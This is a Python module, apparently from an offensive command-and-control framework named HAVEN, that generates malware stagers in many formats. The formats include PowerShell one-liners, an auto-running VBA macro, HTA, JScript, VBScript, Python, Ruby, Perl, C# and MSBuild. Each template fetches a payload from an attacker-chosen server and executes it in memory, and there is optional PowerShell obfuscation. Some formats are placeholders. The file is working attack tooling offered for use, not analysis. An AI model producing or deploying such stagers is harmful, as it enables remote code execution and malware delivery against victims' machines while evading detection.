"""
Stager Generator — Generate stager payloads for various languages
Supports PowerShell, VBA, HTA, JavaScript, Python, and more
"""

import base64
import json
import os
import random
import string
import logging
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field
from enum import Enum

from .parser import Profile


class StagerFormat(Enum):
    """Supported stager formats"""
    POWERSHELL = "ps1"
    VBA = "vba"
    HTA = "hta"
    JAVASCRIPT = "js"
    VBSCRIPT = "vbs"
    PYTHON = "py"
    RUBY = "rb"
    PERL = "pl"
    CSHARP = "cs"
    MSBUILD = "msbuild"
    ISO = "iso"
    OFFICE = "office"
    SHELLCODE = "shellcode"
    EXE = "exe"
    DLL = "dll"


@dataclass
class StagerConfig:
    """Stager generation configuration"""
    server: str = "0.0.0.0"
    port: int = 80
    uri: str = "/beacon/"
    profile: Optional[Profile] = None
    encryption: bool = True
    obfuscation: bool = False
    format: StagerFormat = StagerFormat.POWERSHELL
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            "server": self.server,
            "port": self.port,
            "uri": self.uri,
            "encryption": self.encryption,
            "obfuscation": self.obfuscation,
            "format": self.format.value
        }


class StagerGenerator:
    """
    Generate stager payloads in multiple formats
    
    Supports:
    - PowerShell one-liners
    - VBA macros
    - HTA applications
    - JavaScript/JScript
    - VBScript
    - Python
    - Ruby
    - Perl
    - C#
    - MSBuild
    - ISO files
    - Office documents
    """
    
    def __init__(self, config: Optional[StagerConfig] = None):
        self.config = config or StagerConfig()
    
    def generate(self, config: Optional[StagerConfig] = None) -> Tuple[str, bytes]:
        """
        Generate a stager payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        generators = {
            StagerFormat.POWERSHELL: self._generate_ps1,
            StagerFormat.VBA: self._generate_vba,
            StagerFormat.HTA: self._generate_hta,
            StagerFormat.JAVASCRIPT: self._generate_js,
            StagerFormat.VBSCRIPT: self._generate_vbs,
            StagerFormat.PYTHON: self._generate_python,
            StagerFormat.RUBY: self._generate_ruby,
            StagerFormat.PERL: self._generate_perl,
            StagerFormat.CSHARP: self._generate_csharp,
            StagerFormat.MSBUILD: self._generate_msbuild,
            StagerFormat.ISO: self._generate_iso,
            StagerFormat.OFFICE: self._generate_office,
            StagerFormat.SHELLCODE: self._generate_shellcode,
        }
        
        if self.config.format in generators:
            return generators[self.config.format]()
        else:
            raise ValueError(f"Unsupported format: {self.config.format}")
    
    def generate_all(self, output_dir: str = "payloads") -> Dict[str, bytes]:
        """Generate all stager formats"""
        results = {}
        formats = [f for f in StagerFormat if f != StagerFormat.EXE and f != StagerFormat.DLL]
        
        for fmt in formats:
            self.config.format = fmt
            try:
                filename, content = self.generate()
                filepath = os.path.join(output_dir, filename)
                with open(filepath, 'wb') as f:
                    f.write(content)
                results[filename] = content
                logging.info(f"Generated: {filepath}")
            except Exception as e:
                logging.error(f"Failed to generate {fmt.value}: {e}")
        
        return results
    
    def _generate_ps1(self) -> Tuple[str, bytes]:
        """Generate PowerShell stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
$url = "{url}"
$client = New-Object System.Net.WebClient
$payload = $client.DownloadData($url)
$assembly = [System.Reflection.Assembly]::Load($payload)
$entry = $assembly.EntryPoint
$entry.Invoke($null, (, [string[]] ('{self.config.server}:{self.config.port}')))
'''
        
        # Obfuscate if requested
        if self.config.obfuscation:
            script = self._obfuscate_ps1(script)
        
        return "stager.ps1", script.encode()
    
    def _generate_vba(self) -> Tuple[str, bytes]:
        """Generate VBA macro stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As LongPtr, ByVal lpStartAddress As LongPtr, ByVal lpParameter As LongPtr, ByVal dwCreationFlags As Long, lpThreadId As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal lDest As LongPtr, ByRef lSource As Any, ByVal lLength As Long) As LongPtr

Sub AutoOpen()
    Dim url As String: url = "{url}"
    Dim xmlhttp As Object: Set xmlhttp = CreateObject("MSXML2.XMLHTTP")
    xmlhttp.Open "GET", url, False
    xmlhttp.Send
    Dim payload As Variant: payload = xmlhttp.responseBody
    
    Dim buffer As LongPtr: buffer = VirtualAlloc(0, UBound(payload) + 1, &H3000, &H40)
    Call RtlMoveMemory(buffer, VarPtr(payload(0)), UBound(payload) + 1)
    Call CreateThread(0, 0, buffer, 0, 0, 0)
End Sub
'''
        return "stager.vba", script.encode()
    
    def _generate_hta(self) -> Tuple[str, bytes]:
        """Generate HTA stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
<html>
<head>
<title>HAVEN Stager</title>
</head>
<body>
<script>
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "{url}", false);
x.send();
var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var shellcode = [];
for (var i = 0; i < buf.length; i++) shellcode.push(buf[i]);
var sc = new Uint8Array(shellcode);
var proc = new ActiveXObject("WScript.Shell");
var run = proc.Exec("powershell -e " + btoa(String.fromCharCode.apply(null, sc)));
</script>
</body>
</html>
'''
        return "stager.hta", script.encode()
    
    def _generate_js(self) -> Tuple[str, bytes]:
        """Generate JavaScript stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "{url}", false);
x.send();
var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var sc = [];
for (var i = 0; i < buf.length; i++) sc.push(buf[i]);
var shellcode = new Uint8Array(sc);
var proc = new ActiveXObject("WScript.Shell");
proc.Run("powershell -e " + btoa(String.fromCharCode.apply(null, shellcode)), 0, true);
'''
        return "stager.js", script.encode()
    
    def _generate_vbs(self) -> Tuple[str, bytes]:
        """Generate VBScript stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
Set objXML = CreateObject("Msxml2.XMLHTTP")
objXML.Open "GET", "{url}", False
objXML.Send
payload = objXML.responseBody
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -e " & Base64Encode(payload), 0, True

Function Base64Encode(data)
    Dim objXML, objNode
    Set objXML = CreateObject("MSXML2.DOMDocument")
    Set objNode = objXML.createElement("b64")
    objNode.dataType = "bin.base64"
    objNode.nodeTypedValue = data
    Base64Encode = objNode.text
End Function
'''
        return "stager.vbs", script.encode()
    
    def _generate_python(self) -> Tuple[str, bytes]:
        """Generate Python stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
import requests
import ctypes
import base64

url = "{url}"
payload = requests.get(url).content

# Allocate and execute
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
kernel32.VirtualAlloc.restype = ctypes.c_void_p
kernel32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.c_uint32]

ptr = kernel32.VirtualAlloc(0, len(payload), 0x3000, 0x40)
ctypes.memmove(ptr, payload, len(payload))

kernel32.CreateThread.restype = ctypes.c_void_p
kernel32.CreateThread.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint32, ctypes.c_void_p]

thread = kernel32.CreateThread(0, 0, ptr, 0, 0, 0)
'''
        return "stager.py", script.encode()
    
    def _generate_ruby(self) -> Tuple[str, bytes]:
        """Generate Ruby stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
require "net/http"
require "win32api"

url = URI("{url}")
payload = Net::HTTP.get(url)

# Allocate and execute
kernel32 = Win32API.new("kernel32", "VirtualAlloc", "LIIL", "L")
ptr = kernel32.call(0, payload.bytesize, 0x3000, 0x40)

Win32API.new("kernel32", "RtlMoveMemory", "PPL", "V").call(ptr, payload, payload.bytesize)

Win32API.new("kernel32", "CreateThread", "LLLLLL", "L").call(0, 0, ptr, 0, 0, 0)
'''
        return "stager.rb", script.encode()
    
    def _generate_perl(self) -> Tuple[str, bytes]:
        """Generate Perl stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
use LWP::Simple;
use Win32::API;

my $url = "{url}";
my $payload = get($url);

my $VirtualAlloc = Win32::API->new("kernel32", "VirtualAlloc", "LIIL", "L");
my $ptr = $VirtualAlloc->Call(0, length($payload), 0x3000, 0x40);

my $RtlMoveMemory = Win32::API->new("kernel32", "RtlMoveMemory", "PPL", "V");
$RtlMoveMemory->Call($ptr, $payload, length($payload));

my $CreateThread = Win32::API->new("kernel32", "CreateThread", "LLLLLL", "L");
$CreateThread->Call(0, 0, $ptr, 0, 0, 0);
'''
        return "stager.pl", script.encode()
    
    def _generate_csharp(self) -> Tuple[str, bytes]:
        """Generate C# stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
using System;
using System.Net;
using System.Runtime.InteropServices;

class Program
{{
    [DllImport("kernel32")]
    static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
    
    [DllImport("kernel32")]
    static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    
    [DllImport("kernel32")]
    static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    static void Main()
    {{
        string url = "{url}";
        using (WebClient client = new WebClient())
        {{
            byte[] payload = client.DownloadData(url);
            IntPtr ptr = VirtualAlloc(IntPtr.Zero, (uint)payload.Length, 0x3000, 0x40);
            Marshal.Copy(payload, 0, ptr, payload.Length);
            IntPtr thread = CreateThread(IntPtr.Zero, 0, ptr, IntPtr.Zero, 0, IntPtr.Zero);
            WaitForSingleObject(thread, 0xFFFFFFFF);
        }}
    }}
}}
'''
        return "stager.cs", script.encode()
    
    def _generate_msbuild(self) -> Tuple[str, bytes]:
        """Generate MSBuild stager"""
        url = f"http://{self.config.server}:{self.config.port}{self.config.uri}stager"
        
        script = f'''
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Main">
    <Exec Command="powershell -c Invoke-Expression (New-Object Net.WebClient).DownloadString('{url}')" />
  </Target>
</Project>
'''
        return "stager.msbuild", script.encode()
    
    def _generate_iso(self) -> Tuple[str, bytes]:
        """Generate ISO stager (placeholder)"""
        return "stager.iso", b"# ISO placeholder - use mkisofs to create"
    
    def _generate_office(self) -> Tuple[str, bytes]:
        """Generate Office document stager (placeholder)"""
        return "stager.docx", b"# Office document placeholder"
    
    def _generate_shellcode(self) -> Tuple[str, bytes]:
        """Generate shellcode stager (placeholder)"""
        return "shellcode.bin", b"# Shellcode placeholder - use msfvenom"
    
    def _obfuscate_ps1(self, script: str) -> str:
        """Obfuscate PowerShell script"""
        # Simple obfuscation - variable renaming and string splitting
        obfuscated = script
        
        # Replace variable names
        var_names = ["a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", "m"]
        for i, name in enumerate(["url", "client", "payload", "assembly", "entry"]):
            if name in obfuscated:
                obfuscated = obfuscated.replace(name, var_names[i % len(var_names)])
        
        # Split strings
        import re
        def replace_string(match):
            s = match.group(0)
            if len(s) > 10:
                parts = [s[i:i+3] for i in range(0, len(s), 3)]
                return '("' + '"+ "' + '+"'.join(parts) + '")'
            return s
        
        obfuscated = re.sub(r'"[^"]*"', replace_string, obfuscated)
        
        return obfuscated
    
    def generate_one_liner(self) -> str:
        """Generate a one-liner stager"""
        if self.config.format == StagerFormat.POWERSHELL:
            filename, content = self._generate_ps1()
            # Base64 encode
            b64 = base64.b64encode(content).decode()
            return f"powershell -e {b64}"
        
        return ""


# ─── Convenience Functions ───

def generate_stager(server: str, port: int, format: str = "ps1", obfuscate: bool = False) -> str:
    """Quick stager generation"""
    fmt = StagerFormat(format.lower())
    config = StagerConfig(
        server=server,
        port=port,
        format=fmt,
        obfuscation=obfuscate
    )
    generator = StagerGenerator(config)
    _, content = generator.generate()
    
    if format.lower() == "ps1":
        return base64.b64encode(content).decode()
    return content.decode()


def get_stager_help() -> str:
    """Get help for stager generation"""
    return """
HAVEN Stager Generator — Supported Formats:
  ps1      - PowerShell (most common, recommended)
  vba      - VBA macro for Office documents
  hta      - HTML Application
  js       - JavaScript/JScript
  vbs      - VBScript
  py       - Python (Windows)
  rb       - Ruby (Windows)
  pl       - Perl (Windows)
  cs       - C# source code
  msbuild  - MSBuild project
  iso      - ISO image (placeholder)
  office   - Office document (placeholder)
  shellcode - Raw shellcode (placeholder)

Usage:
  generate <format> <server> <port>
  Example: generate ps1 192.168.1.100 80
"""
